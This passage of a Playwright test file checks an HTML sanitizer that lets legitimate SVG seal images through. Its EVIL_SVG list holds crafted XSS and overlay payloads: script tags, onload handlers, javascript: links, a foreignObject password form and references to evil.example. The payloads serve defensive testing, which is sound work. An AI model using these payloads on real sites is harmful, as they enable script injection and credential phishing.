  + `<text x="65" y="35" ${SEAL_ATTRS}>山</text><text x="35" y="65" ${SEAL_ATTRS}>&amp;</text></svg>`

function svgShape(page: Page, html: string): Promise<unknown> {
  return page.evaluate((h) => {
    const doc = new DOMParser().parseFromString(h, 'text/html')
    return [...doc.body.querySelectorAll('*')].map((el) => [
      el.tagName,
      el.namespaceURI,
      Object.fromEntries([...el.attributes].map((a) => [a.name, a.value])),
      el.children.length ? '' : el.textContent,
    ])
  }, html)
}

test('AC-10: 正規の印影は allowSvg で属性・文字・大きさを保って残る', async ({ page }) => {
  const html = await sanitize(page, SEAL, { allowSvg: true })
  expect(await svgShape(page, html)).toEqual(await svgShape(page, SEAL))
  const box = await page.evaluate((h) => {
    const body = document.getElementById('body')!
    body.innerHTML = `<div style="width:96px;height:96px">${h}</div>`
    const { width, height } = body.querySelector('circle')!.getBoundingClientRect()
    return { width, height }
  }, html)
  expect(box.width).toBeGreaterThan(50)
  expect(box.height).toBeGreaterThan(50)
})

const EVIL_SVG: [string, string][] = [
  ['style 属性', '<svg style="position:fixed;inset:0;width:100vw;height:100vh"><circle r="5" style="fill:url(https://evil.example/)"/></svg>'],
  ['class・id', '<svg class="fixed inset-0 z-50 bg-white" id="__NUXT_DATA__"><text class="fixed" id="a">x</text></svg>'],
  ['style 要素', '<svg><style>#outside{height:0!important}</style><circle r="5"/></svg>'],
  ['foreignObject', '<svg><foreignObject width="100" height="100"><div class="fixed inset-0"><form><input type="password"></form></div></foreignObject></svg>'],
  ['a と href', '<svg><a href="javascript:window.__xss=1" xlink:href="https://evil.example/"><circle r="50"/></a></svg>'],
  ['image・use', '<svg><image href="https://evil.example/t.png"/><use href="#x"/></svg>'],
  ['script', '<svg><script>window.__xss=1</script></svg>'],
  ['イベント属性', '<svg onload="window.__xss=1"><circle r="5" onclick="window.__xss=1"/></svg>'],
  ['animate・set', '<svg><circle r="5"><animate attributeName="r" values="1;999" begin="0s"/><set attributeName="href" to="javascript:1"/></circle></svg>'],
  ['path・rect・g・filter', '<svg><g><rect width="9999" height="9999"/><path d="M0 0"/></g><filter/></svg>'],
  ['SVG に続く HTML 要素', '<svg><circle r="5"/></svg><p>x</p><div class="fixed inset-0 z-50 bg-white">偽</div><img src="https://evil.example/t.png"><input type="checkbox">'],
  ['外部参照の塗り', '<svg><circle r="5" clip-path="url(https://evil.example/)" mask="url(#m)" filter="url(#f)"/></svg>'],
]
for (const [name, dirty] of EVIL_SVG) {
  test(`AC-10: 細工した印影の ${name} を残さない`, async ({ page }) => {
    const html = await sanitize(page, dirty, { allowSvg: true })
    const found = await page.evaluate((h) => {
      const attributes = new Set('xmlns width height viewBox cx cy r fill stroke stroke-width opacity x y text-anchor dy font-size font-family font-weight'.split(' '))
      const doc = new DOMParser().parseFromString(h, 'text/html')
      return [...doc.body.querySelectorAll('*')].flatMap((el) => [
        ...(['svg', 'circle', 'text'].includes(el.tagName) ? [] : [`<${el.tagName}>`]),
        ...[...el.attributes].filter((a) => !attributes.has(a.name)).map((a) => `<${el.tagName} ${a.name}>`),
      ])
    }, html)
    expect(found).toEqual([])
    expect(await page.evaluate((h) => new DOMParser().parseFromString(h, 'text/html').querySelectorAll('svg').length, html)).toBe(1)
    await expectHarmlessWhenRendered(page, html)
  })
}

// ── フックの登録と専用インスタンス ─────────────────────────────────────

test('フック: 通常→SVG→通常と呼んでも結果が変わらない', async ({ page }) => {
  const dirty = '<p style="color:red;position:fixed" class="fixed" id="a">x</p><input type="checkbox" checked><img src="data:image/png;base64,AA=="><svg><circle r="5"/></svg>'
  const [normal1, svg1, normal2, svg2, normal3] = await page.evaluate(([d, s]) => {
    const { sanitizeHtml } = window.__sanitizeHarness
    return [sanitizeHtml(d), sanitizeHtml(s, { allowSvg: true }), sanitizeHtml(d), sanitizeHtml(s, { allowSvg: true }), sanitizeHtml(d)]
  }, [dirty, SEAL] as const)
  expect(normal2).toBe(normal1)
  expect(normal3).toBe(normal1)
  expect(svg2).toBe(svg1)
  expect(await violations(page, normal1!)).toEqual([])
  expect(svg1).toContain('<circle')
})

test('フック: DOMPurify の既定インスタンスを汚さない', async ({ page }) => {
  const [before, after] = await page.evaluate(() => {
    const { sanitizeHtml, defaultPurify } = window.__sanitizeHarness
    const dirty = '<p class="a" id="b" style="position:fixed">x</p><img src="data:image/png;base64,AA==">'
    const first = defaultPurify.sanitize(dirty)
    sanitizeHtml(dirty)
    sanitizeHtml('<svg></svg>', { allowSvg: true })
    return [first, defaultPurify.sanitize(dirty)]
  })
  expect(before).toContain('class="a"')
  expect(after).toBe(before)
})

// ── AC-11 ──────────────────────────────────────────────────────────────

for (const [dirty, expected] of [[null, ''], [undefined, ''], ['', ''], ['.', '.'], ['ただの文 1 < 2', 'ただの文 1 &lt; 2']] as const) {
  test(`AC-11: 本文が ${JSON.stringify(dirty) ?? 'undefined'} でも落ちない`, async ({ page }) => {
    expect(await sanitize(page, dirty)).toBe(expected)
    if (!dirty) expect(await sanitize(page, dirty, { allowSvg: true })).toBe('')
  })
}
